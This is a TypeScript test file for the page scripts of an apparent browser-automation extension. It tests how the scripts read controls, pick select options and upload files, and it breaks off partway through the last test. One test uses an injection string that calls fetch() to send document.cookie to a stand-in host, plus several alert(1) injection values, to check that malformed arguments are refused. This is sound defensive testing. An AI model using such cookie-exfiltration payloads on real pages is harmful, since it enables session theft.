import { describe, expect, it } from "bun:test";
import { createContext, runInContext, runInNewContext } from "node:vm";
import { Window } from "happy-dom";
import * as all from "./page-scripts.ts";
import { chooseScript, closeFieldScript, filePartScript, findElementScript, findListScript, findRefElementScript, giveFilesScript, isScript, keptScript, markedScript, noteListsScript, openFieldScript, readPageScript, readRefsPageScript, type Script, scriptOf, selectScript, shapeScript, toldFieldScript } from "./page-scripts.ts";

/** A page with that list, which its window hears of. scripts/browser-panel-live.ts has a real Chrome open them. */
const pageOf = (multiple = false, appearance = "none") => {
  let loses = (): void => undefined;
  const list = { localName: "select", multiple, options: [], selectedOptions: [], open: false, getBoundingClientRect: () => ({ x: 1, y: 2, width: 3, height: 4 }), matches: () => list.open, addEventListener: (type: string, listener: () => void) => { if (type === "blur") loses = listener; } };
  const document = { activeElement: list as object, querySelector: () => list.open ? list : null }, hears = new Map<string, () => void>(), tasks: (() => void)[] = [];
  const context = createContext({ document, getComputedStyle: () => ({ appearance }), addEventListener: (type: string, listener: () => void, capture: boolean) => { if (capture) hears.set(type, listener); }, scheduler: { postTask: (task: () => void) => tasks.push(task) } });
  return {
    list, document,
    /** another field gets the keyboard */
    loses: (): void => { loses(); },
    found: (): unknown => runInContext(String(openFieldScript), context),
    notes: (): void => { runInContext(String(noteListsScript), context); },
    told: (): void => { runInContext(String(toldFieldScript), context); },
    /** what a press or a key does there, and Chrome or the page after it; a menu of the system is closed again by the time anybody asks */
    does: (types: string[], opens = false): void => { for (const type of types) { hears.get(type)?.(); list.open = opens; for (const task of tasks.splice(0)) task(); list.open = false; } },
  };
};
/** What the script finds where that list is open, whose picker looks like that. */
const found = (multiple: boolean, appearance?: string): unknown => { const page = pageOf(multiple, appearance); page.list.open = true; return page.found(); };
const ITS = { kind: "list", x: 1, y: 2, width: 3, height: 4 };

it("tells of a list that Chrome shows in a window of its own, and of none that is drawn in the page: one of its own, or one of which several can be chosen", () => {
  expect(found(false)).toMatchObject(ITS);
  expect([found(false, "base-select"), found(true), found(true, "base-select")]).toEqual([null, null, null]);
});

it("tells of a list that was open as a press or a key was done with and is closed by itself since, as a Mac does with a menu that has no window", () => {
  const page = pageOf();
  page.does(["mousedown"], true);
  expect(page.found()).toBeNull();
  page.notes();
  for (const types of [["mousedown"], ["click"], ["mouseup"], ["keydown"], ["keypress"], ["keyup"]]) {
    page.does(types, true);
    // whoever looks finds it, until one has told of it
    expect([types, page.found(), page.found()]).toMatchObject([types, ITS, ITS]);
    page.told();
    expect(page.found()).toBeNull();
  }
  // one that was opened since is noted still, also where that was the same list
  page.does(["mousedown"], true);
  page.found();
  page.does(["mousedown"], true);
  page.told();
  expect(page.found()).toMatchObject(ITS);
  // the button that comes up takes nothing back, and what is done there next does
  page.does(["mousedown"], true);
  page.does(["mouseup", "click"]);
  expect(page.found()).toMatchObject(ITS);
  for (const next of ["mousedown", "keydown"]) {
    page.does(["mousedown"], true);
    page.does([next]);
    expect(page.found()).toBeNull();
  }
  // nor is one told of that the page has taken the keyboard from, also where it gave that back
  page.does(["mousedown"], true);
  page.loses();
  expect(page.found()).toBeNull();
  page.does(["mousedown"], true);
  page.document.activeElement = { matches: () => false };
  expect(page.found()).toBeNull();
});

it("tells of a field that is read by itself that it is a secret one, and of any other its name", () => {
  const read = (attributes: Record<string, string>): unknown => {
    const field = { id: "field", localName: "input", type: "text", innerText: "", labels: [], isContentEditable: false, matches: (which: string) => which.includes("input"), getAttribute: (name: string) => attributes[name] ?? null, querySelectorAll: () => [], children: [], getBoundingClientRect: () => ({ left: 0, top: 0, right: 10, bottom: 10 }) };
    return runInNewContext(String(readPageScript("#field", 100, 10)), { document: { body: {}, title: "", querySelector: () => field, createTreeWalker: () => ({}) }, NodeFilter: {}, getComputedStyle: () => ({}), innerWidth: 100, innerHeight: 100, location: { href: "" } });
  };
  expect(read({ "aria-label": "Verification", autocomplete: "one-time-code" })).toMatchObject({ facts: { secret: true } });
  expect(read({ "aria-label": "City" })).toMatchObject({ facts: { name: "City", secret: undefined } });
});

it("names a place where somebody writes by what the page calls it, and never by what is written there", () => {
  const place = { nodeType: 1, isConnected: true, getRootNode: () => ({ elementFromPoint: () => place }), id: "note", localName: "div", innerText: "Dear Kim", labels: [], isContentEditable: true, matches: () => false, getAttribute: (name: string) => name === "aria-label" ? null : name === "title" ? "Letter" : null, contains: () => true, scrollIntoView: () => {}, getBoundingClientRect: () => ({ left: 0, top: 0, right: 10, bottom: 10, width: 10, height: 10 }) };
  const found: unknown = runInNewContext(String(findElementScript("#note")), { document: { querySelector: () => place, elementFromPoint: () => place }, getComputedStyle: () => ({}), innerWidth: 100, innerHeight: 100 });
  expect(found).toMatchObject({ name: "Letter", facts: { name: "Letter" } });
});

/** What a read finds of that page, by its names. happy-dom lays nothing out: each element has a box but one that is `hidden`, or that says `data-flat`. */
function reads(html: string, { selector = null, most = 200 }: { selector?: string | null; most?: number } = {}): string[] {
  const window = new Window();
  try {
    const { document } = window;
    document.body.innerHTML = html;
    type One = typeof document.body;
    const styleOf = (element: One) => {
      const own = (name: string): string => element.style.getPropertyValue(name);
      let cursor = "auto";
      for (let at: One | null = element; at !== null && cursor === "auto"; at = at.parentElement as One | null) cursor = at.style.getPropertyValue("cursor") || "auto";
      const overflow = own("overflow") || "visible";
      return { cursor, display: own("display") || "block", visibility: own("visibility") || "visible", overflowX: overflow, overflowY: overflow, webkitTextSecurity: "none" };
    };
    window.Element.prototype.getBoundingClientRect = function (this: One) {
      const side = this.closest("[hidden]") || this.hasAttribute("data-flat") ? 0 : 10;
      return { left: 0, top: 0, right: side, bottom: side, width: side, height: side };
    } as never;
    window.Element.prototype.checkVisibility = function (this: One, { opacityProperty = false } = {}) { return !opacityProperty || this.closest("[data-clear]") === null; } as never;
    const page = runInNewContext(String(readPageScript(selector, 1_000, most)), { document, NodeFilter: window.NodeFilter, Node: window.Node, CSS: { escape: (id: string) => id }, getComputedStyle: styleOf, innerWidth: 100, innerHeight: 100, location: { href: "" } }) as { elements: { selector: string; name: string }[] };
    // each is found again by its selector, and once
    expect(new Set(page.elements.map((one) => document.querySelector(one.selector))).size).toBe(page.elements.length);
    return page.elements.map((one) => one.name);
  } finally { window.close(); }
}

it("finds each control that a page has made itself, by its role", () => {
  for (const role of ["option", "radio", "switch", "combobox", "menuitemcheckbox", "menuitemradio", "treeitem", "slider", "spinbutton", "searchbox", "textbox", "button", "link", "checkbox", "tab", "menuitem"]) {
    expect([role, reads(`<p>City</p><div role="${role}">Seoul</div><div role="${role}" hidden>Busan</div>`)]).toEqual([role, ["Seoul"]]);
  }
  // what only holds others is none
  for (const role of ["listbox", "radiogroup", "menu", "tablist", "group", "presentation"]) expect([role, reads(`<div role="${role}">Seoul</div>`)]).toEqual([role, []]);
  expect(reads(`<input aria-label="Location" role="combobox"><div role="listbox" tabindex="0"><div role="option">Seoul</div><div role="option" tabindex="-1">Busan</div></div>`)).toEqual(["Location", "Seoul", "Busan"]);
  // a branch of a tree that is open holds others, and its middle is one of them
  expect(reads(`<div role="treeitem">src<div role="group"><div role="treeitem">a.ts</div><div role="treeitem">b.ts</div></div></div>`)).toEqual(["a.ts", "b.ts"]);
});

it("gives interactive elements short refs and keeps the ref map in the isolated world", () => {
  const window = new Window();
  try {
    const { document } = window;
    document.body.innerHTML = `<button id="go">Go</button><input aria-label="Name">`;
    const side = { left: 0, top: 0, right: 20, bottom: 20, width: 20, height: 20 };
    window.Element.prototype.getBoundingClientRect = function () { return side; } as never;
    window.Element.prototype.checkVisibility = function () { return true; } as never;
    document.elementFromPoint = () => document.querySelector("#go") as never;
    const context = { document, NodeFilter: window.NodeFilter, Node: window.Node, CSS: { escape: (id: string) => id }, getComputedStyle: () => ({ display: "block", visibility: "visible", cursor: "auto", overflowX: "visible", overflowY: "visible", webkitTextSecurity: "none" }), innerWidth: 100, innerHeight: 100, location: { href: "https://example.test/" } } as Record<string, unknown>;
    const read = runInNewContext(String(readRefsPageScript(null, 1_000, 10, "snap-1", "doc-1")), context) as { elements: { ref: string; name: string }[]; snapshot: string; snapshot_id: string; document_id: string };
    expect(read.elements).toEqual(expect.arrayContaining([expect.objectContaining({ ref: "@e1", name: "Go" }), expect.objectContaining({ ref: "@e2", name: "Name" })]));
    expect(read.snapshot).toContain("@e1 button \"Go\"");
    expect(read).toMatchObject({ snapshot_id: "snap-1", document_id: "doc-1" });
    expect(runInNewContext(String(findRefElementScript("@e1", "snap-1", "doc-1")), context)).toMatchObject({ x: 10, y: 10, name: "Go" });
    expect(runInNewContext(String(findRefElementScript("@e1", "old", "doc-1")), context)).toEqual({ error: "stale" });
    expect(runInNewContext(String(findRefElementScript("@e1", "snap-1", "other-doc")), context)).toEqual({ error: "stale" });
  } finally { window.close(); }
});

it("finds what can be clicked by no more than the page's word for it: a link that leads nowhere, a handler, a place for the keyboard, the hand of the mouse", () => {
  // as at careers.kakao.com
  expect(reads(`<div><span style="cursor: pointer">지원하기</span></div>`)).toEqual(["지원하기"]);
  expect(reads(`<a>Apply</a><div onclick="go()">Send</div><div tabindex="0">Pick</div><div style="cursor: url(hand.png), pointer">Next</div>`)).toEqual(["Apply", "Send", "Pick", "Next"]);
  // in the order of the page, beside those that are controls anyway
  expect(reads(`<button>One</button><span style="cursor: pointer">Two</span><a href="/three">Three</a>`)).toEqual(["One", "Two", "Three"]);
  // a field that is not to be seen is chosen by its label
  expect(reads(`<label style="cursor: pointer"><input type="radio" hidden>Yes</label>`)).toEqual(["Yes"]);
});

it("tells of each control once, and of nothing that only stands around one or beside it", () => {
  for (const html of [
    // the hand is handed down
    `<div style="cursor: pointer"><b><i>Apply</i></b></div>`,
    `<button style="cursor: pointer"><span style="cursor: pointer" tabindex="0">Apply</span></button>`,
    // a card, and all that hears what is pressed in it
    `<div style="cursor: pointer" onclick="go()" tabindex="0"><p>Engineer</p><a href="/apply">Apply</a></div>`,
    `<div onclick="go()">Engineer<div><span style="cursor: pointer">Apply</span></div></div>`,
    // the label of a field that is told of
    `<label style="cursor: pointer"><input type="checkbox" aria-label="Apply"><span>Apply now</span></label>`,
    `<input id="agrees" type="checkbox" aria-label="Apply"><label for="agrees" style="cursor: pointer">Apply now</label>`,
    // text, what can be scrolled by the keyboard, what a script alone gives it to, and what has no name
    `<div><p>Hello</p><span>there</span></div><a href="/apply">Apply</a>`,
    `<pre tabindex="0" style="overflow: auto">let a;</pre><div tabindex="-1">Main</div><div role="tabpanel" tabindex="0">Panel</div><a name="top"></a><i style="cursor: pointer"></i><button>Apply</button>`,
    `<div style="display: none"><span style="cursor: pointer">Gone</span></div><span style="cursor: pointer; visibility: hidden">Gone</span><button>Apply</button>`,
  ]) expect([html, reads(html)]).toEqual([html, ["Apply"]]);
  // a list is none either: its items are, also where the hand was given to the whole of it, or to what has no box
  for (const list of [`<ul style="cursor: pointer"><li>Seoul</li><li>Busan</li></ul>`, `<div style="cursor: pointer" data-flat><p>Seoul</p><p>Busan</p></div>`]) expect(reads(list)).toEqual(["Seoul", "Busan"]);
  // a page that has the hand everywhere says nothing by it
  expect(reads(`<main style="cursor: pointer"><section id="all"><p>Hello</p><p>there</p></section></main>`, { selector: "#all" })).toEqual([]);
});

it("keeps to as many as it may tell of, and leaves out what may be one before what is one", () => {
  const html = `${`<span style="cursor: pointer">Maybe</span>`.repeat(5)}<button>Send</button><div role="option">Seoul</div>`;
  expect([1, 2, 4, 9].map((most) => reads(html, { most }))).toEqual([["Send"], ["Send", "Seoul"], ["Maybe", "Maybe", "Send", "Seoul"], ["Maybe", "Maybe", "Maybe", "Maybe", "Maybe", "Send", "Seoul"]]);
});

it("never leaves out a button or a field for the options of a long list, and tells of as many of those as there is room for", () => {
  const options = Array.from({ length: 205 }, (_, n) => `Option ${n}`), list = `<div role="listbox" id="list">${options.map((name) => `<div role="option">${name}</div>`).join("")}</div>`;
  expect(reads(`${list}<button>Submit</button>`)).toEqual([...options.slice(0, 199), "Submit"]);
  // nor any other control that the page has made
  expect(reads(`${list}<div role="switch">Remote</div><input aria-label="Name"><span style="cursor: pointer">Maybe</span>`)).toEqual([...options.slice(0, 198), "Remote", "Name"]);
  // who asks for the list alone has all that may be told
  expect(reads(`${list}<button>Submit</button>`, { selector: "#list" })).toEqual(options.slice(0, 200));
});

it("passes over what the page has made transparent, but for a field, which it may draw anew over that", () => {
  const list = `<div data-clear>${`<div role="option">Gone</div>`.repeat(200)}<span style="cursor: pointer">Gone</span></div>`;
  expect(reads(`${list}<div role="option">Seoul</div><span style="cursor: pointer">Apply</span>`)).toEqual(["Seoul", "Apply"]);
  expect(reads(`<label style="cursor: pointer"><input type="checkbox" aria-label="Agree" data-clear>Agree</label>`)).toEqual(["Agree"]);
});

it("names what has no words of its own by those that it points to", () => {
  expect(reads(`<b id="one">Close</b><i id="two" hidden>window</i><svg aria-labelledby="one  two gone" style="cursor: pointer"></svg><button aria-labelledby="one"></button><button aria-labelledby="one">Send</button><svg aria-labelledby="gone" style="cursor: pointer"></svg>`)).toEqual(["Close window", "Close", "Send"]);
});

it("finds a picture that can be clicked where it has a name, and looks at nothing that it is drawn of", () => {
  const path = `<g><path style="cursor: pointer" onclick="go()" aria-label="Line" tabindex="0"></path></g>`;
  for (const svg of [
    `<svg aria-label="Close" style="cursor: pointer">${path}</svg>`, `<svg aria-label="Close" onclick="go()">${path}</svg>`, `<svg aria-label="Close" tabindex="0">${path}</svg>`,
    `<svg style="cursor: pointer"><title>Close</title>${path}</svg>`,
    // what has the hand has no name, and the picture in it has
    `<div style="cursor: pointer"><svg aria-label="Close">${path}</svg></div>`, `<div style="cursor: pointer"><img alt="Close"></div>`,
  ]) expect([svg, reads(svg)]).toEqual([svg, ["Close"]]);
  for (const svg of [`<svg style="cursor: pointer" onclick="go()">${path}</svg>`, `<svg aria-label="Chart">${path}</svg>`, `<svg aria-label="Close" style="cursor: pointer" hidden>${path}</svg>`]) expect([svg, reads(svg)]).toEqual([svg, []]);
  expect(reads(`<button>Close<svg aria-label="Cross" style="cursor: pointer">${path}</svg></button><div style="cursor: pointer">Open<svg aria-label="Arrow">${path}</svg></div>`)).toEqual(["Close", "Open"]);
});

/** A field that has something open, as Chrome has it: that goes as soon as somebody asks how the field is shown and it is shown in another way than before. `insists`: the page's own style says that it stays as it is. */
function fieldOf(display: string, { insists = false, style }: { insists?: boolean; style?: [display: string, priority: string] } = {}) {
  let own = style, moved: string | undefined, was = display;
  const field = {
    open: true, /** what the page can see of it: each change of its style */ seen: [] as unknown[], style: {
      getPropertyValue: () => own?.[0] ?? "", getPropertyPriority: () => own?.[1] ?? "",
      setProperty: (_: string, value: string, priority: string) => { own = [value, priority]; field.seen.push(own); },
    },
    hasAttribute: () => own !== undefined, removeAttribute: () => { own = undefined; field.seen.push("none"); }, matches: () => field.open,
    animate: ({ display }: { display: string[] }) => { moved = display[0]; return { cancel: () => { moved = undefined; } }; },
    computed: () => {
      const now = own?.[1] ? own[0] : insists ? display : moved ?? (own?.[0] || display);
      if (now !== was) field.open = false;
      was = now;
      return { display: now };
    },
  };
  return field;
}

it("closes what a field has open and nothing else that is open by then, and has the page see something of it only where that insists on how the field is shown", () => {
  const closes = (field: ReturnType<typeof fieldOf>) => { runInContext(String(closeFieldScript), createContext({ ovis: { field }, getComputedStyle: (one: typeof field) => one.computed() })); return [field.open, field.computed().display, field.seen]; };
  for (const display of ["inline-block", "block", "inline-flex", "flex", "grid", "inline"]) expect([display, ...closes(fieldOf(display))]).toEqual([display, false, display, []]);
  expect(closes(fieldOf("inline-block", { insists: true }))).toEqual([false, "inline-block", [["inline-flex", "important"], ["", ""], "none"]]);
  // its own style is as it was
  for (const style of [["flex", "important"], ["flex", ""]] as [string, string][]) expect(closes(fieldOf("flex", { insists: true, style }))).toEqual([false, "flex", [["block", "important"], style]]);
  // one that is closed by then is not touched
  const over = fieldOf("block", { insists: true });
  over.open = false;
  expect(closes(over)).toEqual([false, "block", []]);
});

it("is written by its name on another computer too, word for word, with nothing in it but what it takes", () => {
  const given: Script[] = [...Object.values(all).filter(isScript), all.axElementScript(null), readPageScript(null, 20_000, 100), readPageScript("#a", 0, 0), findElementScript('a[title="\\"]'), markedScript(5), findListScript(["`${alert(1)}`\""]), findListScript(["@e1", "s", "d"]), selectScript({ value: "`${alert(1)}`\"" }), selectScript({ index: 1 }), selectScript({ label: "\uB300\uD55C\uBBFC\uAD6D" }), shapeScript(-0.5, 1e-9), chooseScript("`${alert(1)}`"), filePartScript("a-1", 0, "YWJj"), giveFilesScript("a-1", [['"); alert(1); ("', "text/plain", 1, 3]])];
  expect(given.length).toBeGreaterThan(12);
  for (const one of given) {
    const { script, given: its } = JSON.parse(JSON.stringify(one.called)) as Script["called"], there = scriptOf(script, its);
    expect([script, String(there), isScript(there)]).toEqual([script, String(one), true]);
  }
  // what stands there as it is would be a script of whoever sent it
  const ran = "0); fetch('https://elsewhere.test/' + document.cookie); (0";
  for (const [script, ...its] of [
    ["where", 1], ["read", null, ran, 1], ["read", null, 1, ran], ["read", null, 1], ["read", null, 1.5, 1], ["read", null, -1, 1], ["read", {}, 1, 1], ["marked", ran], ["marked", [ran]], ["shape", ran, 1], ["shape", 1, ran], ["shape", 1, null],
    ["find", "a".repeat(1_001)], ["find"], ["choose", 1], ["select", { index: ran }], ["select", {}], ["select", { value: "a", label: "a" }], ["select", { value: "a".repeat(1_001) }], ["find-list", ["#a", "b"]], ["find-list", ["a".repeat(1_001)]], ["find-list", "#a"], ["file-part", ran, 0, ""], ["file-part", "a", ran, ""], ["file-part", "a", 0, ran], ["file-part", "a", 0, "A".repeat(400_001)], ["give-files", ran, []], ["give-files", "a", [["a", "b", ran, 1]]], ["give-files", "a", [["a", "b", 1]]], ["document.cookie"], ["__proto__"], ["constructor"], [""],
  ] as const) expect([script, its, scriptOf(script, its)]).toEqual([script, its, undefined]);
  for (const its of [undefined, null, "a", { 0: "#a", length: 1 }]) expect(scriptOf("find", its)).toBeUndefined();
});

describe("files that go to a field in parts", () => {
  /** A field, and the world beside its page: what each script run on it says. */
  const there = (type = "file") => {
    const told: string[] = [], world = createContext({ atob, File, Event, Uint8Array, DataTransfer: class { files: File[] = []; items = { add: (file: File) => { this.files.push(file); } }; } });
    const field = { type, files: [] as File[], dispatchEvent: ({ type }: Event) => told.push(type) };
    return { field, told, world, runs: (script: Script): unknown => (runInContext(`(${String(script)})`, world) as () => unknown).call(field) };
  };
  const base64 = (text: string): string => Buffer.from(text).toString("base64");

  it("are there as they were, each by its name, and the page hears of them as of a choice", async () => {
    const { field, told, world, runs } = there();
    for (const [nth, part] of [[0, "이력"], [0, "서"], [1, "b"]] as const) runs(filePartScript("a", nth, base64(part)));
    expect([field.files, told]).toEqual([[], []]);
    expect(runs(giveFilesScript("a", [["이력서 \"최종\".pdf", "application/pdf", 5, 9], ["b.txt", "", 6, 1], ["empty", "", 7, 0]]))).toBe(true);
    expect(await Promise.all(field.files.map(async (file) => [file.name, file.type, file.lastModified, await file.text()]))).toEqual([['이력서 "최종".pdf', "application/pdf", 5, "이력서"], ["b.txt", "", 6, "b"], ["empty", "", 7, ""]]);
    expect([told, world["ovisFiles"]]).toEqual([["input", "change"], undefined]);
  });

  it("are given whole or not at all, never with those of an earlier set, and to nothing but such a field", () => {
    for (const [does, type, set, size] of [["one of another set", "file", "b", 1], ["too short", "file", "a", 2], ["no field for files", "text", "a", 1]] as const) {
      const { field, told, runs } = there(type);
      runs(filePartScript("a", 0, base64("x")));
      expect([does, runs(giveFilesScript(set, [["x", "", 1, size]])), field.files, told]).toEqual([does, false, [], []]);
    }
    const { runs } = there();
    runs(filePartScript("a", 0, base64("x")));
    runs(filePartScript("b", 0, ""));
    expect(runs(giveFilesScript("a", [["x", "", 1, 1]]))).toBe(false);
  });
});

it("points at an element by the names that an extension of an Ovis before knows, given what that takes", () => {
  expect([findElementScript("#a"), findRefElementScript("@e1", "s", "d"), all.axElementScript(null)].map(({ called }) => called)).toEqual([
    { script: "find", given: ["#a"] }, { script: "find-ref", given: ["@e1", "s", "d"] }, { script: "ax-element", given: [null] },
  ]);
});

describe("the options of a list", () => {
  /** A page with that in it. happy-dom lays nothing out: each element has a box but one that is `hidden`, and `over` lies over all. */
  function pageOf(html: string) {
    const window = new Window(), { document } = window, told: string[] = [];
    document.body.innerHTML = html;
    window.Element.prototype.getBoundingClientRect = function (this: typeof document.body) { const side = this.closest("[hidden]") ? 0 : 20; return { left: 0, top: 0, right: side, bottom: side, width: side, height: side }; } as never;
    window.Element.prototype.checkVisibility = () => true;
    window.Element.prototype.scrollIntoView = () => undefined;
    // happy-dom knows no label of an option, nor that one is disabled with its group
    Object.defineProperty(window.HTMLOptionElement.prototype, "label", { get(this: typeof document.body) { return this.getAttribute("label") || (this as unknown as { text: string }).text.replace(/\s+/g, " ").trim(); }, configurable: true });
    window.HTMLOptionElement.prototype.matches = function (which: string) { return which === ":disabled" ? this.disabled || this.closest("optgroup[disabled]") !== null : window.Element.prototype.matches.call(this, which); };
    const styleOf = (element: typeof document.body) => ({ display: element.hasAttribute("hidden") ? "none" : "block", visibility: element.style.getPropertyValue("visibility") || "visible", cursor: "auto", overflowX: "visible", overflowY: "visible", webkitTextSecurity: "none" });
    document.elementFromPoint = (() => document.querySelector("#over") ?? document.querySelector("#list")) as never;
    for (const type of ["input", "change"]) document.addEventListener(type, () => told.push(`${type} ${(document.querySelector("#list") as unknown as { value: string }).value}`));
    const context = createContext({ document, Event: window.Event, NodeFilter: window.NodeFilter, Node: window.Node, CSS: { escape: (id: string) => id }, getComputedStyle: styleOf, innerWidth: 100, innerHeight: 100, setTimeout, location: { href: "https://page.test/" } });
    const runs = (script: Script): unknown => JSON.parse(JSON.stringify(runInContext(String(script), context)));
    return {
      document, told, runs, list: document.querySelector("#list") as unknown as { value: string; options: ArrayLike<{ value: string; selected: boolean }>; addEventListener: (type: string, listener: () => void) => void },
      reads: (selector: string | null = null) => (runs(readRefsPageScript(selector, 1_000, 200, "snap-1", "doc-1")) as { elements: { ref: string; tag: string; options?: unknown[]; more_options?: number; multiple?: true }[] }).elements,
      /** whether the page has kept it, a moment later */
      kept: (): unknown => runInContext(String(keptScript), context),
      /** `between`: what the page does as the list gets the keyboard */
      picks: (option: Parameters<typeof selectScript>[0], target: Parameters<typeof findListScript>[0] = ["#list"], between?: () => void) => {
        const found = runs(findListScript(target)) as { error?: string; name?: string; facts?: { name?: string } };
        between?.();
        return found.error ? found : { ...found, ...runs(selectScript(option)) as { error?: string } };
      },
    };
  }
  const COUNTRIES = `<select id="list" aria-label="Country"><option value="">Please choose</option><option value="kr">\n  \uB300\uD55C\uBBFC\uAD6D </option><option value="jp" disabled>\u65E5\u672C</option><optgroup label="Europe"><option value="fr">France</option><option value="gone" hidden>Gone</option></optgroup><optgroup label="Closed" disabled><option value="x">Elsewhere</option></optgroup></select>`;

  it("are told by a read as somebody may choose them, and of nothing else", () => {
    const [list, button] = pageOf(`${COUNTRIES}<button>Go</button>`).reads();
    expect(list).toMatchObject({ ref: "@e1", tag: "select", options: [
      { index: 0, label: "Please choose", value: "", selected: true }, { index: 1, label: "\uB300\uD55C\uBBFC\uAD6D", value: "kr" }, { index: 2, label: "\u65E5\u672C", value: "jp", disabled: true },
      { index: 3, label: "France", value: "fr", group: "Europe" }, { index: 5, label: "Elsewhere", value: "x", group: "Closed", disabled: true },
    ] });
    expect([list!.more_options, list!.multiple, button!.options]).toEqual([undefined, undefined, undefined]);
  });

  it("are told of a long list in part, with the one that is chosen, and in whole as that list is read alone", () => {
    const page = pageOf(`<select id="list">${Array.from({ length: 80 }, (_, n) => `<option value="${n}">Option ${n}</option>`).join("")}</select>`);
    page.list.value = "70";
    const [part] = page.reads(), [all] = page.reads("#list");
    expect([part!.options!.length, part!.options!.at(-1), part!.more_options]).toEqual([51, { index: 70, label: "Option 70", value: "70", selected: true }, 29]);
    expect([all!.options!.length, all!.more_options]).toEqual([80, undefined]);
    // one that nobody sees is not counted either
    const [seen] = pageOf(`<select id="list">${`<option>One</option>`.repeat(50)}<option hidden>Gone</option></select>`).reads();
    expect([seen!.options!.length, seen!.more_options]).toEqual([50, undefined]);
    // however many and however long they are, a read keeps to its size
    const [huge] = pageOf(`<select id="list">${`<option value="${"v".repeat(900)}">${"l".repeat(900)}</option>`.repeat(500)}</select>`).reads("#list");
    expect(JSON.stringify(huge).length).toBeLessThan(25_000);
    expect(huge!.options![0]).toMatchObject({ label: `${"l".repeat(100)}…` });
    expect(huge!.options!.length + huge!.more_options!).toBe(500);
    // and yet the one that is chosen is told, by the page's read too
    const far = pageOf(`<select id="list">${`<option value="${"v".repeat(900)}">Long</option>`.repeat(100)}<option value="last">Last</option></select>`);
    far.list.value = "last";
    for (const selector of [null, "#list"]) {
      const [list] = far.reads(selector);
      expect(list!.options!.at(-1)).toEqual({ index: 100, label: "Last", value: "last", selected: true });
      expect(list!.options!.length + list!.more_options!).toBe(101);
    }
  });

  it("are chosen by value, label or place, and the page hears of it once", () => {
    for (const option of [{ value: "kr" }, { label: "\uB300\uD55C\uBBFC\uAD6D" }, { label: " \uB300\uD55C\uBBFC\uAD6D\n" }, { label: "\uB300\uD55C\uBBFC\uAD6D".normalize("NFD") }, { index: 1 }]) {
      const { list, told, picks, reads } = pageOf(COUNTRIES);
      reads();
      expect([option, picks(option)]).toMatchObject([option, { name: "Country", facts: { name: "Country" } }]);
      expect([list.value, told]).toEqual(["kr", ["input kr", "change kr"]]);
      // it stands there already
      expect([picks(option).error, told.length]).toEqual([undefined, 2]);
      expect(picks({ value: "" }).error).toBeUndefined();
      expect(list.value).toBe("");
    }
  });

  it("are called by what the page shows of them, whatever else is written in them", () => {
    const page = pageOf(`<select id="list"><option value="0">None</option><option value="1" label="Seen">Written</option><option value="2">Written</option></select>`);
    expect(page.reads()[0]!.options).toMatchObject([{ label: "None" }, { label: "Seen" }, { label: "Written" }]);
    expect([page.picks({ label: "Written" }).error, page.list.value]).toEqual([undefined, "2"]);
    expect([page.picks({ label: "Seen" }).error, page.list.value]).toEqual([undefined, "1"]);
  });

  it("are chosen in the list that a ref names, as long as that is of this document and read", () => {
    const page = pageOf(COUNTRIES), option = { value: "fr" };
    expect(page.picks(option, ["@e1", "snap-1", "doc-1"])).toEqual({ error: "stale" });
    page.reads();
    for (const target of [["@e1", "snap-0", "doc-1"], ["@e1", "snap-1", "doc-2"]] as [string, string, string][]) expect(page.picks(option, target)).toEqual({ error: "stale" });
    expect(page.picks(option, ["@e9", "snap-1", "doc-1"])).toEqual({ error: "not_found" });
    expect(page.list.value).toBe("");
    expect([page.picks(option, ["@e1", "snap-1", "doc-1"]).error, page.list.value]).toEqual([undefined, "fr"]);
    expect([page.picks({ value: "kr" }, ["@e1", "", "doc-1"]).error, page.list.value]).toEqual([undefined, "kr"]);
  });

  it("are left as they are where there is no such option or list, or nobody could use it, and it is said why", () => {
    for (const [html, option, error] of [
      [COUNTRIES, { value: "de" }, "no_option"], [COUNTRIES, { label: "Korea" }, "no_option"], [COUNTRIES, { index: 9 }, "no_option"], [COUNTRIES, { value: "gone" }, "no_option"], [COUNTRIES, { index: 4 }, "no_option"],
      [COUNTRIES, { value: "jp" }, "option_disabled"], [COUNTRIES, { label: "Elsewhere" }, "option_disabled"],
      [`<select id="list"><option value="0">None</option><option value="1">Same</option><option value="2">Same</option></select>`, { label: "Same" }, "ambiguous"],
      [COUNTRIES.replace("<select", "<select disabled"), { value: "kr" }, "disabled"], [COUNTRIES.replace("<select", "<select hidden"), { value: "kr" }, "hidden"],
      [COUNTRIES.replace("<select", `<select style="visibility: hidden"`), { value: "kr" }, "hidden"], [`${COUNTRIES}<div id="over"></div>`, { value: "kr" }, "covered"],
      [`<input id="list" value="kr">`, { value: "jp" }, "not_select"], [`<div id="list" role="listbox"></div>`, { value: "kr" }, "not_select"], [`<p>none</p>`, { value: "kr" }, "not_found"],
    ] as const) {
      const page = pageOf(html), before = page.list?.value;
      page.reads();
      expect([html, option, page.picks(option).error]).toEqual([html, option, error]);
      expect([page.list?.value, page.told]).toEqual([before, []]);
    }
    expect(pageOf(COUNTRIES).picks({ value: "kr" }, ["#("]).error).toBe("not_found");
  });

  it("are chosen alone where several can be", () => {
    const page = pageOf(`<select id="list" multiple><option value="a" selected>A</option><option value="b" selected>B</option><option value="c">C</option></select>`);
    expect(page.reads()[0]).toMatchObject({ multiple: true });
    for (const value of ["c", "a"]) {
      expect(page.picks({ value }).error).toBeUndefined();
      expect(Array.from(page.list.options).filter((one) => one.selected).map((one) => one.value)).toEqual([value]);
    }
    expect(page.told).toHaveLength(4);
  });

  it("are chosen for an Ovis before this one as it did that, where the extension is newer", () => {
    for (const [name, given, asNode] of [["select-option", ["#list", "", "", "", "kr"], false], ["select-option", [null, "@e1", "snap-1", "doc-1", "kr"], false], ["ax-element", ["kr"], true]] as const) {
      const page = pageOf(COUNTRIES);
      page.reads();
      const script = scriptOf(name, given)!, says = asNode ? (page.runs as (text: unknown) => unknown)(`(${String(script)}).call(document.querySelector("#list"))`) : page.runs(script);
      expect([name, says, page.list.value, page.told]).toMatchObject([name, { x: 10, y: 10, name: "Country" }, "kr", ["input kr", "change kr"]]);
    }
    expect(pageOf(COUNTRIES).runs(scriptOf("select-option", ["#list", "", "", "", "jp"])!)).toMatchObject({ error: "no_option" });
  });

  it("are said not to be kept where the page puts another one back, at once or as it draws itself anew, in that list or in one in its place", async () => {
    type Page = ReturnType<typeof pageOf>;
    const anew = (page: Page): void => { page.document.querySelector("#list")!.outerHTML = COUNTRIES; };
    for (const [what, does, kept] of [
      ["keeps it", () => undefined, true],
      ["at once", (page) => { page.list.value = ""; }, false],
      ["in a microtask", (page) => { queueMicrotask(() => { page.list.value = "fr"; }); }, false],
